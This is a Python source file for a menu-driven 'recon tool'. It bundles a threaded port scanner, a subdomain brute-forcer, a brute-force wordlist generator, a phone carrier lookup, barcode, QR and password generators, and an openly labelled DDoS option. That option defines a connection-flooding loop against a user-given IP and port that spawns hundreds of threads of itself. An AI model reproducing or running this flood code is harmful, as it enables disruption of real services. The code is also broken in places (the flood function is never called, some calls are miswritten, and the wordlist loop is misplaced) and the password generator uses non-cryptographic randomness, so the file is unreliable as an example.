import os
import time
from tqdm import *
import socket
import random
import itertools
import ipaddress
import qrcode
import pyotp
import queue
from phonenumbers import parse, geocoder, carrier
from pip._vendor.distlib.compat import raw_input
import requests
import pyfiglet
import barcode
import barcode.writer
from pyfiglet import Figlet
import sys
import threading
from barcode import EAN13
from tabulate import tabulate
from queue import Queue
from barcode.writer import ImageWriter

result = pyfiglet.figlet_format(text="RECON TOOL", font="5lineoblique" )
print(result)

options =(" 1. IP scanner \n 2. Port Scanner \n 3. Barcode Generator \n 4. QRCode Generator \n 5. Password Generator \n 6. Wordlist Generator \n 7.Phone number information gathering \n 8. Subdomain Checker \n 9. DDos Attack Tool ")
print(options)
select = int(input("ENTER YOUR CHOICE "R""">>>>--------------->"""))
while True:
    if select == 1:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        if __name__=="__main__" :
            window_size(80,20)
            print (font("IP SCANNER"))
            loading()

            hostname = socket.gethostname()
            IPAddr =  socket.gethostbyname(hostname)
            print("YOUR DEVICE IS: " + hostname)
            print("YOUR IP ADDRESS IS: " + IPAddr)
            raw_input("PRESS ENTER TO EXIT")
            break
    if select == 2:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        def portscan(port):
            try:
                sock=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.connect((target, port))
                return True
            except:
                return False
            
        def get_ports(mode):
            if mode==1:
                for port in range(1,1024):
                    queue.put(port)
            elif mode ==2:
                for port in range(1,49152):
                    queue.put(port)
            elif mode ==3:
                ports =[20,21,22,23,25,53,80,110,443]
                for port in ports:
                    queue.put(port)
            elif mode ==4:
                ports=input("Enter your ports (seperate by blank):")
                ports=ports.split()
                ports = list(map(int,ports))
                for port in ports:
                    queue.put(port)

        def worker():
            while not queue.empty():
                port =queue.get()
                if portscan(port):
                    print("Port {} is open!".format(port))
                    open_ports.append(port)

        def run_scanner(threads, mode):

            get_ports(mode)
            thread_list = []

            for t in range(threads):
                thread = threading.Thread(target = worker)
                thread_list.append(thread)

            for thread in thread_list:
                thread.start()
            
            for thread in thread_list:
                thread.join()

            print("Open ports are :",open_ports)

        if __name__=="__main__" :
            window_size(80,20)
            print (font("PORT SCANNER"))
            loading()
            print(" IT TAKES TIME ACCORDING TO THE PORTS AND PROVIDED IP ")
            target = input("ENTER IP ADDRESS TO SCAN"R""">>>>------>""")
            mode = int(input("ENTER PORT SCAN MODE"R""">>>>------>"""))
            queue = Queue()
            open_ports = []
            run_scanner(100, mode)
            raw_input("PRESS ENTER To EXIT")
            break
        
    if select == 3:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)
        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        def Barcode_Generator(number):
            my_code = EAN13(number, writer=ImageWriter())
            my_code.save("bar_code")

        if __name__=="__main__" :
            window_size(80,20)
            print (font("BARCODE GENERATOR"))
            loading()

            print ("GENERATED BARCODE WILL BE SAVED AS PNG IN THE PRESENT DIRECTORY")
            innumber = input("Enter 12 digit number to generate bar code"R""">>>>--------------->""")
            if len(innumber) != 12 or not innumber.isdigit():
                print("Invalid input. Please enter exactly 12 numeric digits.")
                exit()
            print(innumber)
            Barcode_Generator(innumber)
            raw_input("PRESS ENTER To EXIT")
            break

    if select == 4:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)
        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        def generate_qrcode(data, filename):
            qr = qrcode.QRCode(version=1, box_size=10, border=5)
            qr.add_data(data)
            qr.make(fit=True)
            img = qr.make_image(fill='black', back_color='white')
            img.save(filename)
        if __name__=="__main__" :
            window_size(80,20)
            print (font("QRCODE GENERATOR"))
            loading()

            print ("GENERATED QRCODE WILL BE SAVED AS PNG IN THE PRESENT DIRECTORY")
            s= input("Enter the link to generate QR code"R""">>>>--------------->""")
            generate_qrcode(s,"QR_Code.png")
            raw_input("PRESS ENTER To EXIT")
            break
        
    if select == 5:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        def generate_password(length):
            characters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()}{[]/? "
            password = ''.join(random.choice(characters) for _ in range(length))
            return password
        if __name__=="__main__" :
            window_size(80,20)
            print (font("PASSWORD GENERATOR"))
            loading()

            length = int(input("ENTER THE LENGTH OF THE PASSWORD "R""">>>>--------------->"""))
            print("GENERATED PASSWORD OF LENGTH",length,"IS ",generate_password(length))
            raw_input("PRESS ENTER TO EXIT")
            break

    if select == 6:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        def generate_wordlist(words, filename):
            with open(filename, "w") as file:
                for word in words:
                    file.write(word + "\n")    
        if __name__ == "__main__":
            window_size(colums=80, height=20)
            print(font("WORDLIST GENERATORS"))
            loading()
            print("GENERATED PASSWORD IS SAVED IN THE PRESENT FOLDER/DIRECTORY")
            chrs = raw_input("ENTER THE LETTERS FOR COMBINATION >>>> ")
        
            l = int(raw_input("MINIMUM LENGTH OF THE PASSWORD >>>> "))
            k = l

            j = int(raw_input("MAXIMUM LENGTH OF THE PASSWORD >>>> "))
            n = j + 1

            mtl = len(chrs)

            p = []

            zt = raw_input("[+] Enter the name of the file >>>> ")

            for ltp in range(k, n):
                ans = mtl ** ltp
                p.append(ans)
            tline = sum(p)
            raw_input("ARE YOU READY? [PRESS ENTER]")
            time1 = time.asctime()
            start = time.time()
            psd = open(zt, 'a')

            for i in range(k, n):
                r = i * 100 / n
                l = str(r) + ' percent'
                sys.stdout.write("\r%s" % l)
                sys.stdout.flush()
                psd.flush()

            for xs in itertools.product(chrs, repeat=i):
                psd.write(''.join(xs) + '\n')
                psd.flush()

            psd.close()
            sys.stdout.write("\nDONE SUCCESS\n")
            end = time.time()
            '\t [+] Process Completed             : ',time.asctime()
            total_time = end - start
            rate = tline / total_time

            raw_input("PRESS ENTER TO EXIT")
            break
    
    if select == 7:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))
        def window_size(colums = 750, height =30):
            os.system("cls")
            os.system(f'mode con: cols={colums} lines={height}')
        
        if __name__ == "__main__":
            window_size(colums=80, height=20)
            print(font("PHONE NUMBER SCANNER"))
            loading()
        
            def num_scanner(phn_num):
                number = parse(phn_num)
                print(number)
                description = geocoder.description_for_number(number, "en")
                supplier = carrier.name_for_number(number, "en")
                info = [["COUNTRY", "SUPPLIER"], [description, supplier]]
                data = str(tabulate(info, headers="firstrow", tablefmt="github"))
                return data
            
            if __name__ == "__main__" :
                number=input("ENTER PHONE NUMBER "R""">>>>--------------->""")
                print(num_scanner(number))
                raw_input("PRESS ENTER TO EXIT")
                break

    if select == 8:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))

        def window_size(columns=80, height=20):
            os.system('cls' if os.name == 'nt' else 'clear')
            os.system(f"mode con: cols={columns} lines={height}" if os.name == 'nt' else '')

        if __name__ == "__main__":
            window_size(columns=80, height=20)
            print(font("SUBDOMAIN SCANNER"))
            loading()

            print("IT TAKES TIME ACCORDING TO THE DOMAIN")
            print("USING DEFAULT ADDED WORDLIST WITH 649649 WORDS")
            domain = input("ENTER THE DOMAIN TO SCAN >>>>---------------> ")
            with open("subdomain.txt",'r') as file:
                content = file.read()
            subdomains = content.splitlines()
            for subdomain in subdomains:
                url = f"https://{subdomain}.{domain}"
                try:
                    requests.get(url)
                    print("[+] Discovered subdomain:", url)
                except requests.ConnectionError:
                    print("[-] Subdomain not found:", url)
            raw_input("PRESS ENTER TO EXIT")
            break
    if select == 9:
        def loading():
            for _ in tqdm(range(100), desc="LOADING...", ascii=False, ncols=75):
                time.sleep(0.01)

        def font(text):
            cool_text = Figlet(font="slant")
            return str(cool_text.renderText(text))

        def window_size(columns=80, height=20):
            os.system('cls' if os.name == 'nt' else 'clear')
            os.system(f"mode con: cols={columns} lines={height}" if os.name == 'nt' else '')

        if __name__ == "__main__":
            window_size(columns=80, height=20)
            print(font("SDDOS"))
            loading()
            target = input("ENTER IP ADDRESS TO SCAN"R""">>>>------>""")
            port = int(input("ENTER PORT SCAN MODE"R""">>>>------>"""))
            fake_ip = "198.168.1.115"
            already_connected = 0

            def attach():
                while True:
                    s =socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target,port))
                    s.sendto(("GET /" + target + "HTTP/1.1\r\n").encode(ascii),(target, port))
                    s.sendto(("GET /" + fake_ip + "HTTP/1.1\r\n").encode(ascii),(target, port))
                    s.close()
                    global already_connected
                    already_connected +=1
                    if already_connected %500 ==0:
                        print(already_connected)
                    
                    for i in range(500):
                        thread = threading.thread(target = attach)
                        thread.start()
            raw_input("PRESS ENTER TO EXIT")
            break